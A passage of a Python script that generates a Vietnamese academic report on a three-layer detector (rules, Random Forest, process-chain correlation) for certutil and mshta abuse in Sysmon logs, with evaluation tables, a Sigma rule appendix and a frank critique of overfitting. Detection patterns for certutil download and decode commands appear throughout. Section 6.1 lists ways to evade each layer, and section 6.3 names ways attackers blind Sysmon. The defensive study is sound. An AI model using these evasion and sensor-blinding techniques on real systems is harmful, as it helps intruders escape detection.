            ["Mạng & Đích ghi (3)", "cmdline_has_url, cmdline_has_urlcache, cmdline_target_in_userwritable", "Boolean", "Bắt tải tài nguyên từ xa và ghi ra vùng công cộng"],
            ["Cờ chức năng (4)", "cmdline_has_decode, cmdline_has_encode, cmdline_has_hashfile, cmdline_has_store", "Boolean", "Phân biệt tác vụ quản trị hợp lệ với giải mã payload"],
            ["Độ dài lệnh (2)", "cmdline_length, parent_cmdline_length", "Số nguyên", "Phản ánh cấu trúc câu lệnh phức tạp / obfuscated"],
            ["Cha & Đặc quyền (3)", "parent_name, parent_is_standard, integrity_level", "Phân loại / Bool", "Phát hiện tiến trình cha bất thường (V03, V04)"],
        ],
        col_widths_cm=[3.4, 5.6, 2.5, 4.5],
    )

    add_sec(doc, "4.2. Lớp 1 — Phát hiện dựa trên luật tĩnh tương đương Sigma (detector_rule.py)")
    add_body(
        doc,
        "Lớp 1 áp dụng tập luật tĩnh tương đương chuẩn Sigma [10] (biểu diễn YAML đầy đủ tại Phụ lục A) trực tiếp trên từng dòng EID 1, gồm 7 điều kiện quyết định độc lập và 1 điều kiện bổ sung ngữ cảnh lý do (một sự kiện bị gắn cờ khi thỏa ≥ 1 điều kiện):"
    )
    add_bullet(doc, "(1) có cờ urlcache; (2) is_renamed = True; (3) parent_name nằm ngoài 5 tiến trình hệ thống chuẩn (explorer, cmd, powershell, svchost, services); hoặc (4) có -decode kèm đích ghi nằm trong thư mục user-writable.", bold_prefix="Nhánh certutil.exe (4 điều kiện độc lập): ")
    add_bullet(doc, "(1) chứa URL http(s)://; (2) chuỗi CommandLine không chứa 'program files'; (3) kiểu chữ hoa-thường lẫn lộn quanh 'mshta.exe'; cùng nhánh bổ trợ lý do (4) tiến trình cha là powershell.exe kèm URL (vốn là tập con của điều kiện 1, giúp làm rõ ngữ cảnh chuỗi trong log cảnh báo).", bold_prefix="Nhánh mshta.exe (3 điều kiện độc lập + 1 lý do bổ trợ): ")
    add_note_box(doc, "Nhận xét về độ rộng của luật mshta:", "Điều kiện 'program files' not in cmd_lower tuy khớp sạch với giả định lab (ứng dụng HTA hợp lệ đặt trong Program Files) nhưng rất rộng: trên máy doanh nghiệp thật, bất kỳ tệp .hta quản trị hợp lệ nào nằm ngoài Program Files đều sẽ gây False Positive. Khi triển khai thực tế cần thay bằng whitelist theo đường dẫn triển khai IT hoặc chữ ký số.")

    add_sec(doc, "4.3. Lớp 2 — Phát hiện dựa trên Học máy Random Forest (train.py)")
    add_body(
        doc,
        "Lớp 2 huấn luyện mô hình RandomForestClassifier (scikit-learn [11], 200 cây quyết định, class_weight='balanced', random_state=42). Ba cột phân loại (original_filename, parent_name, integrity_level) được mã hóa One-Hot và đồng bộ thứ tự cột bằng reindex(columns=train_columns, fill_value=0) khi suy luận."
    )
    add_body(
        doc,
        "Để tránh rò rỉ dữ liệu do các dòng lặp lại trong cùng kịch bản, dữ liệu được chia bằng Group Split theo scenario_id (tỉ lệ 70/30): với seed=42, tập Train gồm 10 kịch bản (520 dòng) và tập Test held-out gồm 4 kịch bản chưa xuất hiện lúc huấn luyện là B01 (60), BG (4), P01 (60) và V02 (20) — tổng 144 dòng. Ngoài seed=42, báo cáo bổ sung đánh giá độ ổn định trên 20 seed (0–19) và kiểm định chéo Leave-One-Scenario-Out (LOSO, 14 folds) bằng script eval_robustness.py để phản ánh trung thực khả năng tổng quát hóa."
    )

    add_sec(doc, "4.4. Lớp 3 — Tương quan chuỗi và đồ thị hành vi (correlate.py)")
    add_body(
        doc,
        "Lớp 3 đọc trực tiếp toàn bộ 7.322 sự kiện Sysmon (EID 1, 3, 11), lập chỉ mục cây tiến trình theo ProcessGuid/ParentProcessGuid để truy ngược tiến trình ông (grandparent), và quét trong cửa sổ 30 giây [t0, t0 + 30s] sau mỗi LOLBin. Điểm chain_score (0–4) cộng +1 cho mỗi tín hiệu sau (đạt ≥ 1 là gắn cờ):"
    )
    add_bullet(doc, "Chuỗi 2 tầng bất thường (parent ∈ {cmd.exe, powershell.exe}, grandparent ≠ explorer.exe) đi kèm URL hoặc urlcache trong CommandLine.", bold_prefix="Tín hiệu 1: ")
    add_bullet(doc, "Phát sinh ít nhất 1 kết nối mạng thực tế (EID 3) trùng ProcessGuid trong vòng 30 giây.", bold_prefix="Tín hiệu 2: ")
    add_bullet(doc, "Ghi ít nhất 1 tệp (EID 11) trùng ProcessGuid vào thư mục user-writable hoặc \\markers\\ (loại trừ ground_truth.csv, \\d05_lab\\logs\\, \\d05_lab\\out\\).", bold_prefix="Tín hiệu 3: ")
    add_bullet(doc, "Sinh ít nhất 1 tiến trình con thực sự (EID 1 có ParentProcessGuid trùng ProcessGuid, loại trừ conhost.exe).", bold_prefix="Tín hiệu 4: ")

    add_sec(doc, "4.5. Cơ chế kết hợp Ensemble (evaluate.py & eval_robustness.py)")
    add_body(
        doc,
        "Hệ thống ghép dự đoán 3 lớp theo ProcessGuid và tính tổng phiếu vote_sum = rule_flag + ml_pred + chain_flag theo hai chiến lược: Ensemble OR (vote_sum ≥ 1, ưu tiên Recall) và Ensemble Đa số (vote_sum ≥ 2, lọc cảnh báo giả đơn lẻ từ 1 lớp). Bên cạnh phép đánh giá trên 144 mẫu held-out (seed=42), báo cáo còn ghép kết quả Lớp 2 LOSO với Lớp 1 và Lớp 3 trên đủ 664 mẫu để kiểm chứng trực tiếp sự khác biệt giữa OR và Đa số khi có một lớp mắc lỗi."
    )

    # =========================================================================
    # CHƯƠNG 5: KẾT QUẢ THỰC NGHIỆM, PHÂN TÍCH LỖI VÀ TỰ KIỂM CHỨNG
    # =========================================================================
    add_chapter(doc, "5", "Kết quả thực nghiệm, phân tích lỗi và tự kiểm chứng")

    add_sec(doc, "5.1. Thước đo đánh giá")
    add_body(
        doc,
        "Hệ thống được đánh giá dựa trên 4 thành phần ma trận nhầm lẫn (TP, TN, FP, FN) với 4 chỉ số: Precision = TP/(TP+FP), Recall = TP/(TP+FN), F1 = 2·Precision·Recall/(Precision+Recall), và FPR = FP/(FP+TN). Trong môi trường SOC/EDR thực tế, giữ FPR thấp là yêu cầu sống còn để tránh quá tải cảnh báo (alert fatigue)."
    )

    add_sec(doc, "5.2. Phân tích lỗi và quá trình tinh chỉnh từ v1 sang v2")
    add_body(
        doc,
        "Ở phiên bản v1, cả Lớp 1 và Lớp 3 đều phát sinh False Positive lớn. Kiểm tra trực tiếp tệp rule_predictions_v1.csv và chain_predictions_v1.csv cho thấy nguyên nhân chính xác như ở Bảng 5.1: tại Lớp 3 v1, 180/240 FP (toàn bộ B01, B02 và B03, trong đó chỉ 1 mẫu B03 đồng thời dính ghi file) xuất phát từ tín hiệu 'sinh 1 tiến trình con' bắt nhầm conhost.exe; 60/240 FP còn lại (B05) xuất phát từ tín hiệu 'chuỗi 2 tầng bất thường (powershell.exe -> cmd.exe)'. Ngoài việc loại trừ conhost.exe và gắn điều kiện URL cho chuỗi 2 tầng, bản v2 còn loại trừ thêm đường dẫn log lab (ground_truth.csv, \\logs\\, \\out\\) để phòng ngừa nhiễu ghi tệp."
    )
    add_styled_table(
        doc,
        "Bảng 5.1: Kết quả phân tích lỗi và tinh chỉnh Lớp 1, Lớp 3 từ v1 sang v2",
        ["Lớp & Phiên bản", "TP / FP / FN / TN", "F1", "FPR", "Nguyên nhân FP chính xác & Cách khắc phục"],
        [
            ["Lớp 1 — v1", "360 / 60 / 0 / 244", "0.923", "19.7%", "60/60 mẫu B05 bị báo nhầm do luật 'khoảng trắng kép' bắt trúng 2 dấu cách PowerShell tự sinh."],
            ["Lớp 1 — v2", "360 / 0 / 0 / 304", "1.000", "0.0%", "Bỏ tiêu chí khoảng trắng kép; giữ check kiểu chữ hỗn hợp + Program Files (vẫn bắt 100% V01)."],
            ["Lớp 3 — v1", "360 / 240 / 0 / 64", "0.750", "78.9%", "180 FP (B01–B03) do tín hiệu 'sinh 1 tiến trình con' (conhost.exe; 1 mẫu B03 kèm ghi file); 60 FP (B05) do chuỗi 2 tầng (powershell→cmd)."],
            ["Lớp 3 — v2", "360 / 0 / 0 / 304", "1.000", "0.0%", "Loại conhost.exe, yêu cầu chuỗi 2 tầng kèm URL/urlcache, đồng thời loại trừ đường dẫn log lab (\\logs\\, \\out\\, ground_truth.csv)."],
        ],
        col_widths_cm=[2.6, 3.0, 1.3, 1.4, 7.7],
        font_sz=10.5,
    )

    add_sec(doc, "5.3. Kết quả đánh giá tổng hợp, Kiểm định 20-seed, LOSO và Giá trị của Ensemble")
    add_body(
        doc,
        "Bảng 5.2 tổng hợp kết quả đánh giá trên cả hai chế độ: (1) cấu hình ban đầu seed=42 (144 mẫu held-out) và (2) đánh giá độ ổn định khắc nghiệt hơn với 20 seed (0–19) và Leave-One-Scenario-Out (14 folds trên đủ 664 mẫu) chạy từ eval_robustness.py."
    )
    add_styled_table(
        doc,
        "Bảng 5.2: Kết quả đánh giá tổng hợp 3 lớp, 20-seed, LOSO và Ensemble",
        ["Mô hình / Chế độ đánh giá", "Phạm vi", "TP / FP / FN / TN", "Precision", "Recall", "F1", "FPR"],
        [
            ["Lớp 1 (Rule v2)", "664 mẫu (in-sample tuned)", "360 / 0 / 0 / 304", "1.000", "1.000", "1.000", "0.0%"],
            ["Lớp 3 (Chain v2)", "664 mẫu (in-sample tuned)", "360 / 0 / 0 / 304", "1.000", "1.000", "1.000", "0.0%"],
            ["Lớp 2 (ML — seed=42)", "144 mẫu held-out", "80 / 0 / 0 / 64", "1.000", "1.000", "1.000", "0.0%"],
            ["Lớp 2 (ML — 20 seed 0–19)", "20 lần Group Split", "10/20 seed đạt 1.000", "—", "—", "0.789 (min 0.250)", "—"],
            ["Lớp 2 (ML — LOSO 14 folds)", "Toàn bộ 664 mẫu", "300 / 60 / 60 / 244", "0.833", "0.833", "0.833", "19.7%"],
            ["Ensemble OR (dùng ML LOSO)", "Toàn bộ 664 mẫu", "360 / 60 / 0 / 244", "0.857", "1.000", "0.923", "19.7%"],
            ["Ensemble Đa số (dùng ML LOSO)", "Toàn bộ 664 mẫu", "360 / 0 / 0 / 304", "1.000", "1.000", "1.000", "0.0%"],
        ],
        col_widths_cm=[4.2, 3.2, 3.0, 1.4, 1.3, 1.7, 1.2],
        bold_last=True,
        font_sz=10.0,
    )
    add_body(
        doc,
        "Hai phát hiện quan trọng cần diễn giải thận trọng từ Bảng 5.2: Thứ nhất, do 664 mẫu chỉ gồm 17 chuỗi CommandLine lặp lại, chỉ số F1 = 1.000 trên seed=42 không phản ánh năng lực tổng quát hóa thực tế. Khi kiểm định chặt bằng 20 seed (trung bình F1 = 0.789, thấp nhất 0.250) và Leave-One-Scenario-Out (F1 = 0.833, FPR = 19.7%), Random Forest bỏ sót toàn bộ 60/60 mẫu P04 (do chỉ duy nhất P04 dùng -decode nên khi tách P04 ra test, tập train không có mẫu -decode nào) và báo nhầm toàn bộ 60/60 mẫu B05. Thứ hai, đối với phép thử Ensemble trên cấu hình LOSO, vì Lớp 1 v2 và Lớp 3 v2 vốn đều đạt 100% (và đã được tinh chỉnh trên chính tập 664 mẫu này), biểu quyết Đa số (≥ 2/3) về mặt toán học chắc chắn cho kết quả 100% bất kể Lớp 2 dự đoán thế nào. Do đó, dòng Ensemble Đa số trong Bảng 5.2 không có giá trị chứng minh rằng kết hợp 3 lớp tốt hơn các lớp độc lập, mà chỉ minh họa một tính chất kiến trúc hẹp: khả năng chặn lan truyền báo động giả đơn lẻ so với phép OR (phép OR thừa hưởng nguyên 60 FP từ Lớp 2, đẩy FPR lên 19.7%)."
    )

    add_sec(doc, "5.4. Kết quả Ablation Study đầy đủ trên 3 lớp")
    add_body(
        doc,
        "Bảng 5.3 tổng hợp đầy đủ kết quả Ablation từ ablation_result.txt cùng phép thử bổ sung loại bỏ đường dẫn riêng của lab (\\markers\\) khỏi Lớp 3 trong eval_robustness.py."
    )
    add_styled_table(
        doc,
        "Bảng 5.3: Kết quả Ablation Study đầy đủ trên cả 3 lớp phát hiện",
        ["Lớp", "Cấu hình thử nghiệm", "TP / FN", "Recall", "F1", "Nhận xét kỹ thuật"],
        [
            ["Lớp 1", "Đầy đủ luật v2", "360 / 0", "1.000", "1.000", "Các luật có tính dự phòng cao"],
            ["Lớp 1", "Bỏ kiểm tra 'Program Files'", "300 / 60", "0.833", "0.909", "Sót 60 mẫu P01 (riêng luật này bắt 240/360)"],
            ["Lớp 1", "Bỏ luật '-decode' user-writable", "300 / 60", "0.833", "0.909", "Sót toàn bộ 60 mẫu P04"],
            ["Lớp 1", "Bỏ luật 'urlcache'", "340 / 20", "0.944", "0.971", "Sót 20 mẫu P03 (V02/V03 còn đổi tên/parent)"],
            ["Lớp 2", "Đầy đủ 18 đặc trưng (seed=42)", "80 / 0", "1.000", "1.000", "Đúng trên 4 kịch bản held-out (B01, BG, P01, V02)"],
            ["Lớp 2", "Bỏ nhóm URL (url, urlcache)", "80 / 0", "1.000", "1.000", "Vẫn đạt 80/80 nhờ target_in_userwritable & độ dài"],
            ["Lớp 2", "Bỏ đường dẫn / parent / đổi tên / tham số", "80 / 0", "1.000", "1.000", "Mỗi nhóm đơn lẻ vẫn được các nhóm khác bù trừ"],
            ["Lớp 2", "Bỏ nhóm độ dài lệnh", "20 / 60", "0.250", "0.400", "Sụp mạnh: sót 60/60 P01 (Shortcut Learning)"],
            ["Lớp 3", "Đầy đủ 4 tín hiệu v2", "360 / 0", "1.000", "1.000", "Bắt toàn bộ 360 mẫu tấn công"],
            ["Lớp 3", "Bỏ đường dẫn riêng lab '\\markers\\'", "197 / 163", "0.547", "0.707", "Lọt toàn bộ P01 (60), V01 (60) và 43/60 P02"],
            ["Lớp 3", "Bỏ tín hiệu 'ghi file' (EID 11)", "117 / 243", "0.325", "0.491", "Chỉ riêng EID 11 gánh 359/360 mẫu (99.7%)"],
            ["Lớp 3", "Chỉ giữ 'tiến trình con'", "0 / 360", "0.000", "0.000", "Không kích hoạt do .hta lab không spawn shell"],
        ],
        col_widths_cm=[1.5, 4.4, 1.8, 1.3, 1.2, 5.8],
        font_sz=10.2,
    )

    add_sec(doc, "5.5. Giải thích mô hình bằng SHAP và phát hiện Shortcut Learning")
    add_body(
        doc,
        "Hình 5.1 hiển thị biểu đồ cột ngang SHAP (shap_bar.png) xếp hạng các đặc trưng theo giá trị mean(|SHAP value|) trên tập 144 mẫu held-out (seed=42)."
    )
    add_figure(doc, IMG_SHAP, "Hình 5.1: Biểu đồ cột ngang SHAP xếp hạng mức ảnh hưởng trung bình của các đặc trưng (Lớp 2).", width_cm=13.5)
    add_body(
        doc,
        "Kết hợp SHAP và Ablation làm rõ hai góc nhìn khác nhau: SHAP đo đóng góp biên trên mô hình đầy đủ (cmdline_has_url, cmdline_length, parent_cmdline_length và cmdline_target_in_userwritable có ảnh hưởng cao nhất), trong khi Ablation đo tác động khi rút bỏ hẳn một nhóm đặc trưng (nhóm URL có đặc trưng thay thế nên điểm không giảm, còn nhóm độ dài lệnh không có đặc trưng thay thế cho P01). Cụ thể trên P01, giá trị SHAP trung bình của parent_cmdline_length (+0.205) và cmdline_length (+0.114) là hai yếu tố chi phối."
    )
    add_body(
        doc,
        "Phân tích sâu trường ParentCommandLine và cấu trúc các kịch bản mshta.exe trong dataset.csv gợi ý tác động từ script chạy lab (runner.ps1) lên nhiều đặc trưng tương quan cùng lúc: các kịch bản gọi trực tiếp từ PowerShell chạy runner.ps1 (B01–B04, BG, P02–P04, V02) đều có parent_cmdline_length = 60, trong khi các kịch bản bọc qua cmd /c hoặc powershell -NoProfile -c (P01 = 77, V01 = 81, V04 = 79, V03 = 125) dài hơn rõ rệt. Để kiểm chứng giả thuyết này, tác giả chạy lại LOSO trong eval_robustness.py theo 4 biến thể đặc trưng: (1) bỏ parent_cmdline_length hoặc bỏ đồng thời parent_cmdline_length + parent_name đều không làm giảm FP ở B05 (vẫn TP=300, FP=60 ở B05, FN=60 ở P04, F1=0.833); (2) bỏ cả 2 đặc trưng độ dài (parent_cmdline_length + cmdline_length) khiến F1 giảm xuống 0.727 (sót thêm 60/60 P01, B05 vẫn bị 60 FP), và bỏ cả 3 cột (parent_cmdline_length + parent_name + cmdline_length) làm F1 tụt xuống 0.545 (lỗi lan sang B04, B05, P01, V01, P04); (3) thử nghiệm bổ sung đặc trưng ngữ nghĩa cmdline_target_in_programfiles (19 đặc trưng) giúp ngăn sụp đổ trên P01 ngay cả khi bỏ cả 2 cột độ dài (giữ F1 = 0.833 thay vì 0.727), nhưng vẫn không triệt được 60 FP ở B05. Như vậy, lỗi báo nhầm B05 nhiều khả năng bắt nguồn từ tác động tổng hợp của nhiều đặc trưng tương quan (bao gồm cấu trúc gọi qua cmd /c của harness lab khiến B05 trùng parent_name = cmd.exe và có cmdline_length = 55 ngắn hơn 76 của B04) cùng sự mất cân bằng kịch bản mshta trong tập huấn luyện khi tách B05 (4 kịch bản độc hại so với chỉ 1 kịch bản sạch B04)."
    )

    add_sec(doc, "5.6. Kiểm thử trực tiếp và phạm vi tái lập")
    add_body(
        doc,
        "Toàn bộ dữ liệu log Sysmon (D05_data/), mã nguồn 9 script Python phân tích phía Host (scripts/: parse_label.py, detector_rule.py, train.py, correlate.py, evaluate.py, ablation.py, shap_explain.py, eval_robustness.py, demo_live.py), mô hình model.joblib, tài liệu hướng dẫn (README.md, SAFETY_CHECKLIST.md) cùng 3 tệp cấu hình và mô phỏng vô hại phía máy ảo (lab/runner.ps1, lab/sysmonconfig.xml, lab/admin_tool.hta — kèm cảnh báo chỉ chạy trong VM cô lập) đều đã được công khai tại kho GitHub (https://github.com/chituong1506/D05-LOLBins-Detection). Chỉ còn hai tệp phụ trợ nhỏ của phiên thu bổ sung (runner_fix.ps1 cho batch4 và tệp đối chứng helpdesk.hta) đang lưu trong snapshot S2_SCRIPTS_READY."
    )

    # =========================================================================
    # CHƯƠNG 6: ĐÁNH GIÁ GIỚI HẠN, THREAT MODEL VÀ HƯỚNG PHÁT TRIỂN
    # =========================================================================
    add_chapter(doc, "6", "Đánh giá giới hạn, Threat Model và hướng phát triển")

    add_sec(doc, "6.1. Bề mặt né tránh (Evasion Surface) của từng lớp")
    add_body(doc, "Dưới góc nhìn tấn công thực chiến, từng lớp đơn lẻ đều tồn tại các bề mặt né tránh riêng biệt (hiện dừng ở phân tích lý thuyết và chưa kiểm chứng thực nghiệm):", indent=False)
    add_bullet(doc, "Kẻ tấn công có thể dùng tham số thay thế như certutil -verifyctl -f -split http://..., thay dấu '-' bằng '/' (/decode), hoặc chèn chuỗi giả chứa 'program files' vào đường dẫn/comment của lệnh mshta inline (mshta vbscript:Execute(...) // program files).", bold_prefix="Bypass Lớp 1 (Rule): ")
    add_bullet(doc, "Khai thác hiện tượng shortcut learning bằng Adversarial Padding — đệm khoảng trắng hoặc thay đổi độ dài tên đường dẫn để đưa cmdline_length rơi vào vùng của mẫu benign.", bold_prefix="Bypass Lớp 2 (ML): ")
    add_bullet(doc, "Sử dụng tấn công fileless thực thi trên RAM (không phát sinh EID 11), chèn lệnh ngủ quá cửa sổ 30 giây (Sleep > 30s), hoặc thực hiện PPID Spoofing thật bằng API UpdateProcThreadAttribute (PROC_THREAD_ATTRIBUTE_PARENT_PROCESS) trỏ về explorer.exe.", bold_prefix="Bypass Lớp 3 (Chain): ")
    add_bullet(doc, "Patch trường OriginalFileName trong section .rsrc (chấp nhận mất chữ ký số) hoặc chuyển sang các LOLBin khác ngoài mshta/certutil.", bold_prefix="Bypass bộ lọc đầu vào: ")

    add_sec(doc, "6.2. Giới hạn cốt lõi về dữ liệu, đặc trưng và phương pháp")
    add_bullet(doc, "664 mẫu sau làm sạch chỉ chứa đúng 17 chuỗi CommandLine duy nhất lặp lại; tập nền thủ công BG quá nhỏ (4 mẫu); P03/V02/V03 mới có 20 mẫu. Do đó các biến thể V01–V04 chưa làm lọt detector bản v2 và chưa có bằng chứng thực nghiệm đối chiếu cho các kịch bản bypass ở mục 6.1.", bold_prefix="Độ đa dạng dữ liệu & kịch bản: ")
    add_bullet(doc, "Lớp 3 phụ thuộc rất mạnh vào đường dẫn đặc thù của lab (\\markers\\): khi bỏ chuỗi này, Recall sụt từ 1.000 xuống 0.547 (lọt toàn bộ P01, V01 và 43/60 P02). Đồng thời việc tinh chỉnh Lớp 1 và Lớp 3 ở v2 trên cùng 664 mẫu là dạng in-sample tuning.", bold_prefix="Phụ thuộc đặc thù lab & in-sample tuning: ")
    add_bullet(doc, "Kiểm định 20-seed (mean F1 = 0.789, min = 0.250) và LOSO (F1 = 0.833, FPR = 19.7%) cho thấy Lớp 2 dễ suy giảm mạnh khi gặp kỹ thuật mới chưa có trong train (P04) hoặc mẫu benign dùng chung parent cmd.exe (B05).", bold_prefix="Độ nhạy tổng quát hóa Lớp 2: ")
    add_bullet(doc, "Tệp .hta vô hại không spawn shell con khiến nhánh child process của Lớp 3 chưa được kiểm chứng; Sysmon trong lab chưa bật EID 7 (ImageLoad) để cung cấp bằng chứng trực tiếp cho việc nạp mshtml.dll / cryptnet.dll; đồng thời do sysmonconfig.xml chỉ lọc FileCreate (EID 11) theo \\Users\\, \\Temp\\ và D05_Lab nên Lớp 3 sẽ không quan sát được các tệp ghi ra ngoài ba phạm vi thư mục này (ví dụ C:\\ProgramData\\).", bold_prefix="Giới hạn mô phỏng & telemetry: ")

    add_sec(doc, "6.3. Kiến trúc triển khai thực tế (SIEM/SOC) và rủi ro vận hành")
    add_body(
        doc,
        "Đồ án hiện tại thực hiện phát hiện offline/batch (Detection, không phải Prevention). Khi triển khai vào môi trường doanh nghiệp, 3 lớp phát hiện có thể tích hợp vào kiến trúc SIEM/SOC: máy trạm cài Sysmon kèm Winlogbeat/Wazuh Agent đẩy sự kiện real-time về SIEM/Kafka (lọc trước theo OriginalFileName để giảm >95% lưu lượng); Lớp 1 chuyển thành luật Sigma; Lớp 2 bọc model.joblib thành microservice chấm xác suất; Lớp 3 chạy theo vòng đời tiến trình tới EID 5 trên Redis/Flink."
    )
    add_body(
        doc,
        "Trước khi bật vận hành thực tế cần giải quyết 3 rủi ro cốt lõi: (1) Thu log benign thật của doanh nghiệp trong 2–4 tuần để huấn luyện lại mô hình và chạy chế độ Audit Mode nhằm tinh chỉnh ngoại lệ cho quản trị viên/GPO; (2) Thay whitelist đường dẫn cứng bằng tổ hợp chặt gồm chữ ký số, tài khoản dịch vụ và đường dẫn chuẩn (lưu ý chữ ký số không chống được DLL Side-Loading hay Signed Binary Proxy Execution); (3) Bảo vệ cảm biến Sysmon trước nguy cơ bị làm mù (fltmc unload, nạp config rỗng, ETW patching) bằng cơ chế Protected Process Light (PPL), đẩy log ra SIEM ngoài máy và giám sát Sysmon EID 4/16."
    )

    add_sec(doc, "6.4. Kết luận và hướng phát triển")
    add_body(
        doc,
        "Đồ án D05 đã hoàn thành quy trình từ dựng lab cô lập an toàn, thu thập 7.322 sự kiện Sysmon, xây dựng và tinh chỉnh hệ thống phát hiện LOLBins 3 lớp đến tự phản biện định lượng bằng 20-seed (mean F1 = 0.789), Leave-One-Scenario-Out (F1 = 0.833, FPR = 19.7%), Ablation Study (phát hiện lệ thuộc \\markers\\ với Recall giảm còn 0.547) và kiểm chứng loại bỏ đặc trưng LOSO/SHAP (phát hiện cụm đặc trưng tương quan bị ảnh hưởng bởi cấu trúc harness runner.ps1). Trong giai đoạn phát triển tiếp theo, hệ thống cần được cải tiến theo 4 hướng: (1) bổ sung đặc trưng ngữ nghĩa độc lập với harness chạy lab (cmdline_target_in_programfiles, entropy, mixed-case) và loại bỏ sự lệ thuộc vào đường dẫn \\markers\\; (2) chạy đo thực nghiệm các biến thể bypass (-verifyctl, /decode, mshta inline) có đối chiếu HTTP access log để kiểm chứng nguyên nhân thiếu EID 3 ở V03/V04; (3) mở rộng sang rundll32.exe, regsvr32.exe, bitsadmin.exe kèm Sysmon EID 7 (ImageLoad), Process Monitor, phân tích PE và EID 22 (DNS); và (4) kết hợp AMSI/WDAC/ASR để tiến tới khả năng ngăn chặn chủ động (Prevention)."
    )

    # =========================================================================
    # TÀI LIỆU THAM KHẢO (CHUẨN IEEE)
    # =========================================================================
    p_ref = doc.add_heading("TÀI LIỆU THAM KHẢO", level=1)
    p_ref.paragraph_format.page_break_before = True
    p_ref.paragraph_format.space_after = Pt(10)
    p_ref._p.get_or_add_pPr().append(
        parse_xml(f'<w:pBdr {nsdecls("w")}><w:bottom w:val="single" w:sz="12" w:space="4" w:color="000000"/></w:pBdr>')
    )

    refs = [
        "[1] MITRE Corporation, \"MITRE ATT&CK Enterprise Matrix,\" https://attack.mitre.org/, truy cập 12/2026.",
        "[2] LOLBAS Project Contributors, \"Living Off The Land Binaries, Scripts and Libraries (LOLBAS),\" https://lolbas-project.github.io/, truy cập 12/2026.",
        "[3] MITRE ATT&CK, \"System Binary Proxy Execution: Mshta (T1218.005),\" https://attack.mitre.org/techniques/T1218/005/, truy cập 12/2026.",
        "[4] MITRE ATT&CK, \"Ingress Tool Transfer (T1105),\" https://attack.mitre.org/techniques/T1105/, truy cập 12/2026.",
        "[5] MITRE ATT&CK, \"Deobfuscate/Decode Files or Information (T1140),\" https://attack.mitre.org/techniques/T1140/, truy cập 12/2026.",
        "[6] Microsoft Learn, \"PE Format — Win32 Apps & Version Information Resources,\" https://learn.microsoft.com/en-us/windows/win32/debug/pe-format, truy cập 12/2026.",
        "[7] M. Russinovich & T. Garnier, \"Sysmon (System Monitor) — Microsoft Sysinternals,\" https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon, truy cập 12/2026.",
        "[8] L. Breiman, \"Random Forests,\" Machine Learning, vol. 45, no. 1, pp. 5–32, Oct. 2001.",
        "[9] S. M. Lundberg and S.-I. Lee, \"A Unified Approach to Interpreting Model Predictions (SHAP),\" Advances in Neural Information Processing Systems (NeurIPS), vol. 30, 2017.",
        "[10] SigmaHQ, \"Sigma — Generic Signature Format for SIEM Systems,\" https://github.com/SigmaHQ/sigma, truy cập 12/2026.",
        "[11] F. Pedregosa et al., \"Scikit-learn: Machine Learning in Python,\" Journal of Machine Learning Research (JMLR), vol. 12, pp. 2825–2830, 2011.",
        "[12] F. Barr-Smith, X. Ugarte-Pedrero, M. Graziano, R. Spolaor, and I. Martinovic, \"Survivalism: Systematic Analysis of Windows Malware Living-Off-The-Land,\" Proc. IEEE Symposium on Security and Privacy (S&P), pp. 1557–1574, 2021.",
        "[13] T. Ongun, J. W. Stokes, J. B. Or, K. Tian, F. Tajaddodianfar, J. Neil, C. Seifert, A. Oprea, and J. C. Platt, \"Living-Off-The-Land Command Detection Using Active Learning,\" Proc. International Symposium on Research in Attacks, Intrusions and Defenses (RAID), pp. 442–455, 2021.",
        "[14] MITRE ATT&CK, \"Masquerading: Rename Legitimate Utilities (T1036.003),\" https://attack.mitre.org/techniques/T1036/003/, truy cập 12/2026.",
        "[15] MITRE ATT&CK, \"Command and Scripting Interpreter: Visual Basic (T1059.005),\" https://attack.mitre.org/techniques/T1059/005/, truy cập 12/2026.",
    ]
    for ref in refs:
        p = doc.add_paragraph()
        p.alignment = WD_ALIGN_PARAGRAPH.JUSTIFY
        p.paragraph_format.left_indent = Cm(0.8)
        p.paragraph_format.first_line_indent = Cm(-0.8)
        p.paragraph_format.space_after = Pt(5)
        p.paragraph_format.line_spacing = 1.25
        r = p.add_run(ref)
        r.font.name = FONT_MAIN
        r.font.size = Pt(12)
        r.font.color.rgb = BLACK

    # =========================================================================
    # PHỤ LỤC A: QUY TẮC SIGMA YAML HỢP LỆ & TƯƠNG ĐƯƠNG 100% VỚI CODE LỚP 1
    # =========================================================================
    p_app = doc.add_heading("PHỤ LỤC A: QUY TẮC SIGMA YAML TƯƠNG ĐƯƠNG LỚP 1", level=1)
    p_app.paragraph_format.page_break_before = True
    p_app.paragraph_format.space_after = Pt(10)
    p_app._p.get_or_add_pPr().append(
        parse_xml(f'<w:pBdr {nsdecls("w")}><w:bottom w:val="single" w:sz="12" w:space="4" w:color="000000"/></w:pBdr>')
    )
    add_body(
        doc,
        "Hai quy tắc Sigma YAML hợp lệ dưới đây ánh xạ đầy đủ toàn bộ các điều kiện của scripts/detector_rule.py (gồm cả kiểm tra parent bất thường cho certutil.exe và kiểu chữ hoa-thường hỗn hợp cho mshta.exe):",
        indent=False,
    )
    add_code_block(
        doc,
        "Phụ lục A.1: Sigma Rule cho certutil.exe (urlcache, đổi tên, parent bất thường, decode user-writable)",
        "title: Suspicious CertUtil Abuse (D05 Layer 1)\n"
        "id: e4b7c29a-5f13-4d8a-9c21-8b6e0d3a1f01\n"
        "status: experimental\n"
        "logsource:\n"
        "    category: process_creation\n"
        "    product: windows\n"
        "detection:\n"
        "    selection_orig:\n"
        "        OriginalFileName: 'CertUtil.exe'\n"
        "    cond_urlcache:\n"
        "        CommandLine|contains: 'urlcache'\n"
        "    cond_decode:\n"
        "        CommandLine|contains: '-decode'\n"
        "    cond_userwritable:\n"
        "        CommandLine|contains:\n"
        "            - '\\\\Users\\\\Public\\\\'\n"
        "            - '\\\\Temp\\\\'\n"
        "            - '\\\\Users\\\\'\n"
        "    filter_not_renamed:\n"
        "        Image|endswith: '\\\\certutil.exe'\n"
        "    filter_standard_parents:\n"
        "        ParentImage|endswith:\n"
        "            - '\\\\explorer.exe'\n"
        "            - '\\\\cmd.exe'\n"
        "            - '\\\\powershell.exe'\n"
        "            - '\\\\svchost.exe'\n"
        "            - '\\\\services.exe'\n"
        "    condition: >\n"
        "        selection_orig and (\n"
        "            cond_urlcache or\n"
        "            (cond_decode and cond_userwritable) or\n"
        "            not filter_not_renamed or\n"
        "            not filter_standard_parents\n"
        "        )\n"
        "level: high\n"
        "tags:\n"
        "    - attack.command_and_control\n"
        "    - attack.t1105\n"
        "    - attack.defense_evasion\n"
        "    - attack.t1140\n"
        "    - attack.t1036.003"
    )
    add_code_block(
        doc,
